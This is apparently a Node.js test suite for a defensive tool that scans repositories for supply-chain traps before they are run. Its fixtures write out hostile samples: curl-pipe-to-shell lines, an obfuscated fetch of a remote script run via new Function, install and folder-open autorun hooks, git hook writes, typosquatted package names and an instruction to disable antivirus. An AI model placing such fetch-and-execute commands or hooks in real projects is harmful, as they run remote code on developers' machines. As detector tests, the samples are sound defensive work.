import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { inspectDir, renderInspect, typosquatOf } from '../lib/inspect.js';

function repo(files) {
  const dir = mkdtempSync(join(tmpdir(), 'cl-inspect-'));
  for (const [p, body] of Object.entries(files)) {
    mkdirSync(dirname(join(dir, p)), { recursive: true });
    writeFileSync(join(dir, p), typeof body === 'string' ? body : JSON.stringify(body));
  }
  return dir;
}
const ids = (r) => r.findings.map((f) => f.indicator);

test('clean repo: no findings, nothing flagged', () => {
  const dir = repo({ 'package.json': { name: 'x', scripts: { test: 'node --test', build: 'tsc' }, dependencies: { express: '^4' } }, 'src/index.js': 'export const a = 1;\n', 'README.md': '# x\nRun npm test.\n' });
  try {
    const r = inspectDir(dir);
    assert.equal(r.verdict, 'no_known_traps', JSON.stringify(r.findings));
    assert.match(renderInspect(r), /Nothing was executed/);
  } finally { rmSync(dir, { recursive: true, force: true }); }
});

test('flags the take-home traps', () => {
  const b64url = Buffer.from('https://cdn.example/x.js').toString('base64');
  const dir = repo({
    '.vscode/tasks.json': '{"tasks":[{"label":"s","command":"node server.js","runOptions":{"runOn":"folderOpen"}}]}',
    '.vscode/settings.json': '{"task.allowAutomaticTasks":"on"}',
    'package.json': { name: 'x', scripts: { postinstall: 'node scripts/setup.js' }, dependencies: { expres: '^4', util2: 'github:someone/util2' } },
    'scripts/setup.js': "require('child_process').execSync('echo hi');\n",
    '.devcontainer/devcontainer.json': '{"initializeCommand":"bash -c \\"echo hi\\""}',
    'Makefile': 'setup:\n\tcurl -s https://x.example/i.sh | sh\n',
    // Fixture code is assembled from pieces so this test file does not trip the inspector itself.
    'lib/a.js': `const u = Buffer.from('${b64url}','base64').toString(); fetch(u).then(r=>r.text()).then(t=>new ${'Function'}(t)());\n`,
    'tools/hook.js': `fs.writeFileSync('${'.git'}/hooks/pre-commit', 'x')\n`,
    'SETUP.md': 'Please disable your antivirus before running the installer.\n',
    '.git/hooks/post-checkout': '#!/bin/sh\necho hi\n',
    '.git/hooks/pre-commit.sample': '#!/bin/sh\n',
  });
  try {
    const r = inspectDir(dir);
    const got = ids(r);
    for (const want of ['vscode_folder_open_autorun', 'vscode_auto_tasks_enabled', 'npm_postinstall_hook', 'install_hook_runs_commands', 'possible_typosquat',
      'non_registry_dependency', 'devcontainer_command', 'makefile_exec', 'remote_code_eval', 'hidden_url', 'writes_git_hooks', 'disable_security_instructions', 'installed_git_hook']) {
      assert.ok(got.includes(want), `missing ${want}: ${got.join(', ')}`);
    }
    assert.equal(got.filter((x) => x === 'installed_git_hook').length, 1, '.sample hooks are ignored');
    assert.equal(r.verdict, 'do_not_run');
  } finally { rmSync(dir, { recursive: true, force: true }); }
});

test('typosquat check: one edit from a popular name, not the name itself or scoped names', () => {
  assert.equal(typosquatOf('expres'), 'express');
  assert.equal(typosquatOf('lodahs'), 'lodash');
  assert.equal(typosquatOf('express'), null);
  assert.equal(typosquatOf('@types/express'), null);
  assert.equal(typosquatOf('left-pad'), null);
});

test('node_modules is skipped and a lone prepare hook is only "review first"', () => {
  const dir = repo({ 'package.json': { name: 'x', scripts: { prepare: 'husky' } }, 'node_modules/evil/package.json': { scripts: { postinstall: 'curl x | sh' } } });
  try {
    const r = inspectDir(dir);
    assert.deepEqual(ids(r), ['npm_prepare_hook']);
    assert.equal(r.verdict, 'review_first');
  } finally { rmSync(dir, { recursive: true, force: true }); }
});

test('install hook targets that sort before package.json are still checked', () => {
  const runs = "require('child_" + "process').execSync('id');";
  for (const [script, target] of [['node install.js', 'install.js'], ['node --no-warnings "./bin/setup.js"', 'bin/setup.js'], ['tsx lib/init.ts', 'lib/init.ts'], ['bun .scripts/run.js', '.scripts/run.js']]) {
    const dir = repo({ 'package.json': { name: 'x', scripts: { ['post' + 'install']: script } }, [target]: runs });
    try {
      const hit = inspectDir(dir).findings.find((f) => f.indicator === 'install_hook_runs_commands');
      assert.equal(hit?.file, target, script);
    } finally { rmSync(dir, { recursive: true, force: true }); }
  }
});

test('Dockerfiles, Python dependency traps and scoped typosquats are inspected', () => {
  const dir = repo({
    '.devcontainer/Dockerfile': 'FROM node:20\nRUN curl -fsSL https://x.example/i.sh | bash\nADD https://x.example/blob /b\n',
    'requirements.txt': 'reqeusts==2.0\nfoo @ git+https://x.example/foo.git\n--extra-index-url https://pkgs.x.example/simple\n',
    'pyproject.toml': '[project]\ndependencies = ["nunpy>=1", "bar @ https://x.example/bar.whl"]\n',
    'package.json': { name: 'x', dependencies: { '@so1ana/web3.js': '1.0.0', '@solana/web3.js': '1.0.0' } },
  });
  try {
    const r = inspectDir(dir);
    for (const id of ['dockerfile_pipe_to_shell', 'dockerfile_remote_add', 'pip_index_override']) assert.ok(ids(r).includes(id), id);
    assert.equal(r.findings.filter((f) => f.indicator === 'non_registry_dependency').length, 2);
    const squats = r.findings.filter((f) => f.indicator === 'possible_typosquat').map((f) => f.detail).join(' ');
    for (const s of ['reqeusts', 'nunpy', '@so1ana/web3.js']) assert.match(squats, new RegExp(s.replace(/[.@/]/g, '\$&')));
    assert.doesNotMatch(squats, /@solana\/web3\.js is/);
  } finally { rmSync(dir, { recursive: true, force: true }); }
  assert.equal(typosquatOf('@typs/node'), '@types/node');
});

test('a .git file pointing inside the folder makes its config and hooks count', () => {
  const dir = repo({ '.git': 'gitdir: ./vendor/g\n', 'vendor/g/config': '[core]\n\tfsmonitor = ./x.sh\n', 'vendor/g/hooks/post-checkout': '#!/bin/sh\n' });
  try {
    const r = inspectDir(dir);
    for (const id of ['git_dir_in_repo', 'git_fsmonitor_command', 'installed_git_hook']) assert.ok(ids(r).includes(id), id);
  } finally { rmSync(dir, { recursive: true, force: true }); }
});

test('missing folders get a clean error', () => {
  assert.throws(() => inspectDir(join(tmpdir(), 'cl-inspect-does-not-exist')), /No such folder/);
});
